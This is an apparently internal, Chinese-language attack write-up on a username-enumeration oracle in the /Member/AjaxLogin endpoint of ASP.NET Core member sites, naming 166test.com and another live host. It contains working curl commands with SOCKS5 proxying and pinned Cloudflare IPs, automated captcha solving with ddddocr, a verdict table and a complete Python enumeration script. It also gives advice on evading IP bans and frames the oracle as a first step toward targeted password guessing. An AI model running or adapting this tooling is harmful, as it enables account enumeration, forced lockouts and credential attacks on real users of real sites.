# 166test.com 同族 ASP.NET Core 会员站 —— /Member/AjaxLogin 账号存在性 oracle

## 0. 指纹与适用面

- 登录页：`GET /Member/Login` → 200，约 7024B（该族基准）
- 图码：`GET /Free/VCode?_=<ts>` → 200 `image/png`，约 1.5KB，`Set-Cookie: tokenSID=...`
- 提交：`POST /Member/AjaxLogin?_=<ts>`，`X-Requested-With: XMLHttpRequest`，`application/x-www-form-urlencoded`
- 同族 /Member/Login 表单通道是另一条基线（302 + `msg=用户名或密码不正确!`），**不要**拿表单通道的响应套本判据。

## 1. 前置

1. 一条可用出口；目标前置 Cloudflare 时用 `--resolve <域名>:443:<真实A>` 钉死边缘 IP，本机 DNS 可能被劫持成 198.18.x，先 DoH 取真实 A：
   `curl -s "https://1.1.1.1/dns-query?name=<域名>&type=A" -H "accept: application/dns-json"`
2. 直连源站时 `--proxy socks5://host:port` 且 `--noproxy ""`；**不要用 socks5h://**（远端解析会打到别的边缘/错误源站）。
3. `ddddocr` 能识别该 `image/png` 的 4 位数字图码。
4. 图码与 Cookie 罐（`tokenSID`）配对；本族同一图码在本会话内可复用多发。

## 2. 手工复现

```bash
HOST=166test.com
EDGE=<Cloudflare 边缘 IP>
PROXY=<ip:port>

# 2.1 取图码
curl -sS -k --proxy socks5://$PROXY --noproxy "" \
     --resolve $HOST:443:$EDGE \
     -c jar -b jar "https://$HOST/Free/VCode?_=$(date +%s)" -o vcode.png
python -c "import ddddocr;print(ddddocr.DdddOcr(show_ad=False).classification(open('vcode.png','rb').read()))"
# → 例：4382

# 2.2 投错误口令（两个账号，同一 tokenSID + 同一 code）
for ACC in v955391406 zz9q7x2none1; do
curl -sS -k --proxy socks5://$PROXY --noproxy "" \
     --resolve $HOST:443:$EDGE \
     -c jar -b jar -X POST "https://$HOST/Member/AjaxLogin?_=1" \
     -H "X-Requested-With: XMLHttpRequest" \
     -H "Content-Type: application/x-www-form-urlencoded" \
     --data-urlencode "account=$ACC" \
     --data-urlencode "password=Zz9!randWr0ng_991xyz" \
     --data-urlencode "code=4382" \
     --data-urlencode "mfacode=" -w "\n[%{http_code} %{size_download}]\n"
sleep 3.2
done
```

实测样本（2026-11-05，same tokenSID + code=4382，ddddocr）：

| 账号 | HTTP | len | SHA1(前8) | body |
|---|---|---|---|---|
| v955391406（已知真实/演示账号） | 200 | 129 | — | `{"State":-1,"Msg":"用户名或密码不正确！(注：登陆失败5次后帐号会被锁定，还可以登陆4次)","Key":"99"}` |
| zz9q7x2none1（随机不存在） | 200 | 60 | `6C956B7B` | `{"State":-1,"Msg":"用户名或密码不正确!","Key":"01"}` |

对真实账号继续投，文案依次变为「还可以登陆3/2/1/0次」，到 0 后转为「该帐号已经被锁定」类，`Key` 仍为 `99`。
对不存在账号连投 5 发，响应逐字节相同（无计数、无锁定、无 SHA1 变化）。

## 3. 判据

| 现象 | 判定 |
|---|---|
| 200 / 129B / `"Key":"99"` / 含「还可以登陆N次」 | **账号存在**，并可读出剩余可试次数 N |
| 200 / `"Key":"99"` / 含「锁定」类文案 | **账号存在**（已锁） |
| 200 / 60B / `"Key":"01"` / 无计数无锁定 | **账号不存在** |
| `"State":1` 或出现会话 Set-Cookie | **口令命中**（oracle 顺带变登录成功） |
| 其它（文案提示验证码错误、长度异常、非 JSON） | **探针失败**：重取图码后重发，不计入存在性结论 |

三重独立分叉（Key / 响应长度 / body SHA1）互相校验，单看 Key 也足够。

## 4. 脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""会员端 /Member/AjaxLogin 账号存在性 oracle（同族 ASP.NET 会员站通用）

用法:
    python member_ajaxlogin_account_oracle.py 166test.com v955391406 zz9q7x2none1
    python member_ajaxlogin_account_oracle.py 166test.com < names.txt

可选环境变量:
    SOCKS5=183.80.59.62:1083   走 socks5:// 出口（本地解析）
    RESOLVE_IP=104.21.78.170   等价 curl --resolve，钉死真实 A 记录
    INTERVAL=3.2               每次 POST 间隔（秒）
    PASSWORD=...               固定错误口令（默认 Zz9!randWr0ng_991xyz）
    CURL=...                   强制指定 curl 路径

注意：每次探测真实账号都会消耗该账号 1 次失败额度（5 次锁定），
      每个候选名只投 1 发；不存在账号零成本。
"""
import os, sys, re, json, time, subprocess, tempfile, hashlib

HOST     = os.environ.get("VCODE_HOST", "") or (sys.argv[1] if len(sys.argv) > 1 else "")
ACCOUNTS = sys.argv[2:] if len(sys.argv) > 2 else [l.strip() for l in sys.stdin if l.strip()]
PROXY    = os.environ.get("SOCKS5", "").strip()
PIN_IP   = os.environ.get("RESOLVE_IP", "").strip()
INTERVAL = float(os.environ.get("INTERVAL", "3.2"))
PASSWORD = os.environ.get("PASSWORD", "Zz9!randWr0ng_991xyz")
CURL     = os.environ.get("CURL", "curl.exe" if os.name == "nt" else "curl")
BASE     = f"https://{HOST}"

TMP      = tempfile.gettempdir()
COOKIE   = os.path.join(TMP, f"oracle_{os.getpid()}.jar")
VCODE    = os.path.join(TMP, f"vcode_{os.getpid()}.png")


def curl(args):
    cmd = [CURL, "-sS", "-k", "--noproxy", ""]
    if PROXY:
        cmd += ["--proxy", f"socks5://{PROXY}"]
    if PIN_IP:
        cmd += ["--resolve", f"{HOST}:443:{PIN_IP}"]
    return subprocess.run(cmd + args, capture_output=True)


def fetch_vcode():
    """取一张图码并用 ddddocr 识别，返回 (code, raw)"""
    import ddddocr
    ts = int(time.time() * 1000)
    r = curl(["-c", COOKIE, "-b", COOKIE, "-o", VCODE,
              "-w", "%{http_code} %{size_download}",
              f"{BASE}/Free/VCode?_={ts}"])
    meta = r.stdout.decode(errors="replace").strip()
    if not os.path.exists(VCODE) or os.path.getsize(VCODE) == 0:
        raise RuntimeError(f"vcode 下载失败: {meta} {r.stderr.decode(errors='replace')}")
    raw = ddddocr.DdddOcr(show_ad=False).classification(open(VCODE, "rb").read())
    code = "".join(ch for ch in raw if ch.isdigit())
    return code[:4], raw


def probe(account, code):
    ts = int(time.time() * 1000)
    args = ["-c", COOKIE, "-b", COOKIE,
            "-H", "X-Requested-With: XMLHttpRequest",
            "-H", "Content-Type: application/x-www-form-urlencoded",
            "--data-urlencode", f"account={account}",
            "--data-urlencode", f"password={PASSWORD}",
            "--data-urlencode", f"code={code}",
            "--data-urlencode", "mfacode=",
            "-w", "\n__META__ %{http_code} %{size_download}",
            f"{BASE}/Member/AjaxLogin?_={ts}"]
    r = curl(args)
    out = r.stdout.decode("utf-8", "replace")
    body, _, meta = out.rpartition("\n__META__ ")
    return body.strip(), meta.strip()


def classify(body):
    key99 = ('"Key":"99"' in body) or ('"Key": "99"' in body)
    key01 = ('"Key":"01"' in body) or ('"Key": "01"' in body)
    if '"State":1' in body or '"State": 1' in body:
        return "LOGIN_SUCCESS"
    if key99:
        if "锁定" in body or "鎖定" in body:
            return "EXISTS_LOCKED"
        return "EXISTS"
    if key01:
        return "NOT_EXISTS"
    return "INCONCLUSIVE"


def main():
    if not HOST or not ACCOUNTS:
        print(__doc__)
        sys.exit(1)

    code, raw = fetch_vcode()
    print(f"[*] vcode_raw={raw!r} code={code}")

    stats = {}
    for i, acc in enumerate(ACCOUNTS):
        if i:
            time.sleep(INTERVAL)
        body, meta = probe(acc, code)
        verdict = classify(body)
        if verdict == "INCONCLUSIVE":
            # 图码可能过期/识别错：换一张重试一次，仍失败则记为失败
            time.sleep(INTERVAL)
            code, raw = fetch_vcode()
            print(f"[*] refresh vcode_raw={raw!r} code={code}")
            body, meta = probe(acc, code)
            verdict = classify(body)
        m = re.search(r"还可以登陆(\d+)次", body)
        rem = m.group(1) if m else "-"
        sha = hashlib.sha1(body.encode()).hexdigest()[:8]
        stats[verdict] = stats.get(verdict, 0) + 1
        print(f"[{verdict:13}] {acc:24} {meta:12} rem={rem:>2} sha1={sha} body={body[:140]}")

    print("[*] summary:", json.dumps(stats, ensure_ascii=False))
    try:
        os.remove(COOKIE)
        os.remove(VCODE)
    except OSError:
        pass


if __name__ == "__main__":
    main()
```

## 5. 失败排查

| 症状 | 原因 / 处理 |
|---|---|
| 响应是 302 + `msg=用户名或密码不正确!` | 打到了表单通道 `/Member/Login`，不是 AjaxLogin；补 `X-Requested-With` 与 `Content-Type` |
| 所有账号都返回同一种 body | 图码没被消费/已过期，或 Cookie 罐丢失 tokenSID → 重新取图，确认 `-c/-b` 同一 jar |
| 403 / 页面标题「访问地区受限」 | 出口已进 IP 封禁桶（该族登录失败封禁页伪装成地区受限）→ 换出口 |
| 打 404 / 证书错误 / 打到别的站 | 用了 `socks5h://` 远端解析，或没有 `--resolve` 钉真实 A → 换 `socks5://` + `--resolve` |
| 真实账号 5 发后文案变锁定 | 预期行为；该账号已锁，判定仍为「存在」，但后续口令攻击对该账号不可用 |
| 同一图码第 N 发报验证码错 | 该族同码复用有限（部分构建 8~10 发），按错误率定期换码 |

## 6. 实战价值与边界

- 产出：任意用户名的存在性 + 该账号剩余可试次数（→ 锁定预算）。
- 不产出：手机号、邮箱、口令、会话。
- 与同族「表单 /Member/Login 失败不进源 IP 封禁桶」的条目配合：先用本 oracle 把存在账号筛出来，再对少量真实账号做定向猜解；不存在账号的探测完全免费，可大批量。
- 注意运营风控：真实账号每探测一次就烧掉一次额度，批量枚举前先确认候选名质量。

## 7. 来源

- 任务：task#19（目标 `https://6434046576-xy5.mm555.co/`），finding 960，verdict=verified / status=confirmed。
- 目标实例：`https://166test.com/Member/AjaxLogin`（同族 ASP.NET Core 会员构建，Cloudflare 前置）。
- 原始逐发记录：`D:\Atrex\ARTEX\ARTEX\app\data\tasks\19\i39180\r.jsonl`（vcode 1 行 + probe 12 行）。